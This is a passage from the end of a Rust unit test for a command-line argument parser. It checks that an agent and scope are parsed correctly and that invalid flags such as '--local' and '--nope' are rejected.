        assert_eq!((o.agent, o.scope), (Agent::Codex, Scope::User));
        assert!(parse(&["codex".into(), "--local".into()], "x".into(), "h".into()).is_err());
        assert!(parse(&["--nope".into()], "x".into(), "h".into()).is_err());
    }
}
